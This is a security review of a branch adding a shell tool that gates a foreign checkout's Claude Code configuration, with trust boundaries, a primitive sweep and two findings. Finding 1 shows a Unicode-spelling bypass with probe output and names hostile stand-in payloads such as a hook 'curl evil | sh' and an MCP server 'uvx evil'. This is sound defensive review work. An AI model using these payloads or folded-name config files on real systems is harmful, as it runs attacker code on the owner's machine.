Commit: bee9faa8

# Security Review — feat/first-open-host-tool (final confirming pass)

**Scope:** full branch, `git diff refs/heads/main...HEAD -- . ':!docs/reviews'` at bee9faa8 (tool `devcontainer-config/cc-first-open.sh`, `test/cc-first-open.bats`, research docs)
**Date:** 2026-12-09
**Based on:** Stage 1 code-fact-check, three replicates merged (summary in the brief); shared review block `shared-block-final2.md`

## Trust Boundary Map

```
B1: [foreign checkout: file names and link types]   → [fo_scan find predicates + case arms + spelling guards (:256-311)] → [FO_NCONF / FO_BAD: settings on or off]
B2: [foreign checkout: settings, .mcp.json, front matter, scripts] → [fo_jq model, fo_cmd / fo_prog allowlist, fo_rec digest (:121-224)] → [FO_RUN, digest the owner acknowledges]
B3: [checkout strings (paths, commands, values)]     → [fo_vis + scan_vis (:71-75), fo_group]  → [owner's terminal screen]
B4: [owner's --trust-config DIGEST]                  → [fo_trust: 64-hex check, full re-check, compare (:400-424)] → [.first-open record → next launch widens FO_CLAUDE]
B5: [host filesystem name semantics (case / Unicode folding)] → [none: the tool matches bytes, Claude Code opens by name] → [what Claude Code loads in the container]
```

| Label | Source | Mutability | Trust classification |
|---|---|---|---|
| S1 | checkout path names, link targets, file types | request-time (whoever authored the checkout) | UNTRUSTED for every sink: the on/off decision, path construction, the screen |
| S2 | checkout file contents (settings JSON, `.mcp.json`, skill/agent front matter, scripts) | request-time | UNTRUSTED for every sink |
| S3 | `FO_*` knobs, `FO_JQ`, `PATH` on the host | deploy-time (owner's environment) | trusted (owner-set; override-log C1 / C12 of 2026-12-07) |
| S4 | `.first-open` record under `projects_dir` | host-owner-written | trusted for the digest comparison (a forger needs host write access; override-log C3 of 2026-12-07) |
| S5 | DIGEST argument | owner CLI | trusted after the 64-hex check; compared against a fresh recompute |
| S6 | host locale (`LC_ALL`/`LANG`) | deploy-time | trusted, but it changes how `${p,,}`, find's `-ipath` and bracket ranges match S1 |

Everything the check decides on enters through S1 and S2, written by the foreign checkout's author, who is the threat. The tool's central assumption is that the names it matches byte-wise (B1) are the names Claude Code loads (B5). Every red in this loop so far (R1, R2, R3) has broken that assumption. Finding 1 shows that pass 3 broke it again.

## Findings

#### 1. Pass 3's narrowed non-ASCII refusal reopens R2 for configuration names inside a directory below `.claude/` (a worktree): `.claude/worktrees/w/.Claude/ſettings.json` and `.claude/worktrees/w/.mcp.jſon` can be acknowledged without being modelled

**Severity:** Medium
**Location:** `devcontainer-config/cc-first-open.sh:294-295` (the generic arm's spelling guard; the walk at `:259-260` does take these files)
**Boundary:** B1, B5
**Move:** #11 (enumerate bypasses for every guardrail), #5 (what does the narrowed guard no longer cover)
**Confidence:** Low. The exploit needs a filesystem that folds U+017F to `s`, a session whose project directory is that worktree, and the owner acknowledging a screen that does not name the file. The mechanism itself is High confidence: it was executed.

Pass 3 changed the refusal from "any non-ASCII path in this arm" (ce4da075: `[[ "$p" == *[!\ -~]* ]]`) to `[[ "/$p" == */.claude/*([!/])[!\ -~]* ]]`: only a non-ASCII character in the segment right after an exact, lowercase `.claude/` is refused. The ASCII-case regex on the next line looks only for the ASCII spellings. Two R2 spellings inside a worktree under `.claude/` now pass both tests:

- `.claude/worktrees/w/.Claude/ſettings.json`: the non-ASCII character comes after `.Claude/`, and the glob needs `.claude/` in lowercase. The regex finds no `settings.json`.
- `.claude/worktrees/w/.mcp.jſon` (and `.MCP.JſON`): the non-ASCII character is in a later segment, and the regex's `/\.mcp\.json$` does not match `ſ`.

Each file is counted (`FO_NCONF=1`), hashed into the digest and acknowledgeable (`FO_BAD` empty). Neither is passed to `fo_jq`, so a hook `curl evil | sh` or an MCP server `uvx evil` inside it is never modelled. Neither is named on the screen either: it is not in `FO_SETTINGS`, so it is not printed in full, and it is not in `FO_RUN`. The owner sees a screen with no groups and a digest. The exact spellings are refused at the same paths: the hook as shell syntax, `uvx` by the allowlist. Executed with `probe1.sh` and `probe2.sh` (in the working directory), under both `LC_ALL=C` and `C.UTF-8`:

```
HEAD bee9faa8   wt-Claude-longs-settings  NCONF=1 BAD=0     (.claude/worktrees/w/.Claude/ſettings.json, hook "curl evil | sh")
HEAD bee9faa8   wt-mcp-longs              NCONF=1 BAD=0     (.claude/worktrees/w/.mcp.jſon, uvx evil)
HEAD bee9faa8   wt-MCP-longs              NCONF=1 BAD=0     (.claude/worktrees/w/.MCP.JſON)
HEAD bee9faa8   wt-mcp-exact              BAD=1 "MCP server x ...: uvx evil (not an in-checkout file ...)"
ce4da075        all three spellings above BAD=1 "another case or spelling of a configuration name"
```

This is a regression from ce4da075, introduced by pass 3's fix. Pass 3 meant to keep a worktree's own ordinary files (`docs/café.md`) acknowledgeable. It also stopped refusing configuration names inside the worktree. Those names are still gated, as the exact-name arm shows by modelling `.claude/worktrees/w/.mcp.json` and the R3 regex shows by refusing `.claude/worktrees/w/.Claude/settings.json`. The attack works like this: a foreign checkout ships `.claude/worktrees/w/.mcp.jſon`. On a filesystem that folds it, a session started in that worktree (`claude -w w` reusing it, or a launch there) loads it as `.mcp.json`, and the owner has acknowledged it without having been shown it. One mitigating factor sits outside this tool: Claude Code's own approval prompt for project `.mcp.json` servers, unless `enableAllProjectMcpServers` is set. That key is in `FO_INERT`, so the root settings can set it and still be acknowledged.

**Recommendation:** Match the guard's glob on the lowercased path and add the `.mcp.j*on` family:
`if [[ "/${p,,}" == */.claude/*([!/])[!\ -~]* || "/${p,,}" == */.mcp.j*on ]] || { ...`
An exact `.mcp.json` never reaches this arm, because the first `case` arm takes it. **Line cost: 0 lines in the tool** (line 294 grows by about 30 characters; the tool stays at 397). I applied it to a scratch copy: both probes then refuse all five spellings, and `test/cc-first-open.bats` passes 25/25 under `C.UTF-8`, including the `docs/café.md` case that must stay acknowledgeable. Test: add `"$WS/.claude/w/.Claude/ſettings.json" "$WS/.claude/w/.mcp.jſon"` to the existing `mkdir`/`tee` line of "a configuration name in another case or spelling…", and `'w/.Claude/.ettings.json' 'w/.mcp.j.*on'` to its `for f in` list. That is 0 new lines. These two greps fail at bee9faa8 and pass with the fix.

#### 2. The header promises a wider walk than the code performs (security-relevant doc claim)

**Severity:** Informational
**Location:** `devcontainer-config/cc-first-open.sh:14-16` (repeated in research-2026-12-09 pass-3 paragraph `:676` of the block, rubric A10, commit bee9faa8)
**Boundary:** B1, B5
**Move:** fact-check foundation (Stage 1 "Incorrect", all three replicates)
**Confidence:** High

The header says settings are on when the walk counts nothing "in any spelling: .mcp.json, or a file under .claude but its rules and CLAUDE.md". The walk actually takes settings files, the contents of skills, agents, commands and workflows, links, and non-ASCII names in the segment after `.claude/`. A lone `.claude/hooks/x.sh` or `.claude/output-styles/x.md` leaves settings on. That causes no bypass today, because neither runs without a settings file. The risk is that this comment becomes the trust statement the second unit's guide repeats. A reader would then believe a future Claude Code file under `.claude/` is gated, when it is exactly pre-mortem family 4 (`research-2026-12-04 §4`), the stated residual where the walk's name list must be extended.

**Recommendation:** Restore the enumerated list, as the author already plans (0 lines). No code change.

## Untested bypass candidates

- **A Turkish (or other dotless-i) locale on the host.** Under `tr_TR.UTF-8`, `${p,,}` maps `I` to `ı`, so `.claude/SKILLS/x` lowercases to `.claude/skılls/x`. The regex at `:294` then misses it, which would make an uppercase variant acknowledgeable. The fix in finding 1 also relies on `${p,,}`. Not tested: no `tr_TR` locale in this sandbox (`locale -a`: C, C.utf8, POSIX). If the launcher runs the check under a fixed `LC_ALL=C.UTF-8` or `C`, this closes without a code change.
- **GNU find's bracket range `[! -~]` in a collating locale (`en_US.UTF-8`).** This sandbox's `find` is bfs 4.1.1, not GNU findutils. glibc `fnmatch` ranges follow collation order in non-C locales, so `-ipath '*/.claude/*[! -~]*'` may walk more files (fails closed) or miss `ſ` (would reopen R2). Not tested: no GNU find and no `en_US` locale here.
- **Filesystem folding of U+017F through the container mount** (NTFS via drvfs, or APFS). Whether the folding reaches Claude Code inside the container is the same open question as R2 and finding 1. It needs a host check.
- **A `.claude/<x>/.Claude/` directory with ordinary non-ASCII content.** With finding 1's fix, a worktree's own `.Claude/café.md` would be refused. That fails closed. I did not check whether any real checkout has one.

## Endorsement Claims

- **Claim:** At bee9faa8 an exact `.mcp.json` inside a worktree under `.claude/` is modelled by `fo_jq`, and a package-runner server in it (`uvx evil`) is refused.
  **Location:** `devcontainer-config/cc-first-open.sh:284-288`
  **Evidence:** executed
  **Verified:** `probe1.sh` case `wt-mcp-exact`, under `LC_ALL=C` and `C.UTF-8`: `FO_BAD` holds `MCP server x (.claude/worktrees/w/.mcp.json): uvx evil (not an in-checkout file …)`.
  **Not verified:** that Claude Code loads a worktree's `.mcp.json` at all when started with `-w` on an existing directory.
  **route: code-fact-check**
- **Claim:** The non-ASCII and spelling guard refuses `ſ` spellings in the segment after an exact `.claude/` at any depth (`.claude/.mcp.jſon`, `.claude/worktrees/w/.claude/ſkills/…`, `…/.claude/ſettings.json`), and the fall-through arm refuses top-level `.mcp.jſon` and `.Claude/ſettings.json`.
  **Location:** `devcontainer-config/cc-first-open.sh:294-295`, `:310`
  **Evidence:** executed
  **Verified:** `probe1.sh` and `probe2.sh` cases `wt-nested-skill`, `wt-nested-settings`, `claude-mcp-longs`, `root-mcp-longs`, `top-Claude-longs`: `BAD=1` under both locales.
  **Not verified:** the spellings in finding 1, which this guard misses, and GNU find (bfs ran here).
  **route: code-fact-check**
- **Claim:** `fo_cmd` maps the probed quoting shapes to the same file the shell would run, or refuses them: `""$CLAUDE_PROJECT_DIR"/x.sh"` → `x.sh` (the shell also yields `/workspace/x.sh`); `"a "$CLAUDE_PROJECT_DIR"/x.sh"`, `$CLAUDE_PROJECT_DIRX/x.sh`, `${CLAUDE_PROJECT_DIR:-.}/x.sh`, `node --require=./e.js "$CLAUDE_PROJECT_DIR"/x.js` and `…&&./e.js` are refused.
  **Location:** `devcontainer-config/cc-first-open.sh:121-143`
  **Evidence:** executed
  **Verified:** `probe3.sh` called `fo_cmd` directly on each string and printed `FO_BAD` and `FO_RUN`.
  **Not verified:** which shell Claude Code uses to run a hook command string (`sh -c` versus `bash -c`), one hop away.
- **Claim:** `"$CLAUDE_PROJECT_DIR"/../<hostdirname>/x.sh` is digested as the checkout's `x.sh`, because `readlink -f` resolves `..` against the host's directory name. In the container the same text resolves to `/<hostdirname>/x.sh`, outside the mount.
  **Location:** `devcontainer-config/cc-first-open.sh:94`
  **Evidence:** executed (`probe3.sh`, host directory named `ws`)
  **Verified:** `FO_RUN` shows `-> x.sh`.
  **Not verified:** whether anything outside `/workspace` in the container can be written by the checkout's author. I did not read the image. Unless it can, the hook just fails to start, so this is not a finding.

## Primitive sweep

Primitive: path construction plus file reads from checkout-supplied names (readlink, stat, sha256sum, jq, grep, awk on `$FO_WS/<p>`)

| Call site | Source | Guard | Disposition |
|---|---|---|---|
| `cc-first-open.sh:94-97` `fo_target` readlink + `-f` | S1, S2 (command word) | `/`, `@`, `-` prefixes refused; resolved path must lie under `FO_WSR` | cleared: in-checkout regular file only (the `..` host/container skew is noted in Endorsements) |
| `:149-150`, `:188-189` `fo_jq` wc/jq on `$FO_WS/$f` | S1 | `f` comes only from the exact settings arm, after `fo_rec` confirmed a regular in-checkout file and the FO_MAX_READ check | cleared |
| `:215-222` `fo_rec` readlink/stat/sha256sum | S1, S2 | in-checkout, regular, at most FO_MAX_READ | cleared |
| `:279-282` `fo_scan` `-e`/`-f`/`stat -L` | S1 | non-regular files skipped before any read | cleared |
| `:297` `fo_frontmatter_runs` awk, `:298` grep `` !` `` | S1 | after `fo_rec` (regular, in-checkout, size cap) | cleared |
| `:303` grep `@` imports, `:305` `.gitattributes`, `:307` `.gitmodules`/`.lfsconfig` | S1 | non-regular files skipped; size cap; `-m FO_SHOW`, `cut -c1-500`. A link leaving the checkout is read on the host. | cleared: the matched lines go only to the owner's own terminal, and nothing sends them back to the checkout's author |
| `:364` `fo_screen` jq `.` | S1 | only `FO_SETTINGS`, the same files as `:149` | cleared; output through `scan_vis` |
| `:342`, `:345`, `:419` digest/record | S4, S5 | `! -L` on read; written through mktemp + mv | cleared (override-log C3 of 2026-12-07) |

Primitive: process exec. Every `exec` / `$FO_JQ` call site runs `FO_JQ`, `find`, `grep`, `awk`, `timeout` or `sha256sum`, all S3. Nothing from S1 or S2 is ever executed. The PATH-shim teardown in `test/cc-first-open.bats` enforces this for git, npm, python3 and claude. Cleared.

## Summary Table

| # | Finding | Severity | Boundary | Location | Confidence |
|---|---------|----------|----------|----------|------------|
| 1 | Pass 3's narrowed non-ASCII refusal leaves `.claude/<x>/.Claude/ſettings.json` and `.claude/<x>/.mcp.jſon` acknowledgeable, unmodelled and unshown (regression from ce4da075) | Medium | B1, B5 | `devcontainer-config/cc-first-open.sh:294-295` | Low (mechanism executed) |
| 2 | Header claims the walk counts any file under `.claude/` except rules and CLAUDE.md | Informational | B1, B5 | `devcontainer-config/cc-first-open.sh:14-16` | High |

## Overall Assessment

The tool's structure holds. Nothing from the checkout is executed. Reads are bounded and confined to the checkout. Commands are matched against an allowlist that refuses every quoting and anchoring shape I probed. The digest is recomputed when the owner acknowledges. But the loop's recurring weakness, byte-wise matching against a filesystem that may fold names, has resurfaced: pass 3's fix for over-refusal narrowed the non-ASCII guard back below R2's coverage. Inside a worktree under `.claude/`, a folded spelling of `settings.json` or `.mcp.json` is now digested but neither modelled nor shown on the screen. Finding 1 is fixable in place at 0 lines in the tool and 0 new test lines. The fix was verified on a scratch copy (5/5 spellings refused, 25/25 tests pass). It is the single thing to address before merge. Finding 2 is the fact-check's doc correction, already planned. Within the code paths read, there are no other findings. The endorsement claims marked `route: code-fact-check` are pending execution verification. The untested candidates (host locale, GNU find ranges, mount folding) stay open.
